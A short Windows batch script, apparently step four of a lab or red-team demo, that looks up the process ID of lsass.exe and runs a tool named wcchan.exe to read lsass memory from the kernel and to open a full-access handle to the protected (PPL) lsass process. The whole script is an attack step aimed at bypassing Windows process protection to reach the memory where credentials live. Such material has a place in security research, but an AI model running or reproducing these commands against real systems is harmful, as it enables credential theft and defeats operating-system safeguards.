@echo off
cd /d C:\UmbraLab\km
for /f "tokens=2 delims=," %%a in ('tasklist /fi "imagename eq lsass.exe" /fo csv /nh') do set LSPID=%%~a
echo.
echo  [4] kernel primitives against lsass (PPL)  PID=%LSPID%
echo  - read lsass memory from the kernel, no process handle, no device:
wcchan.exe serve -read %LSPID% 0 16
echo  - open a full-access handle to the PPL process from the kernel:
wcchan.exe serve -hget %LSPID%
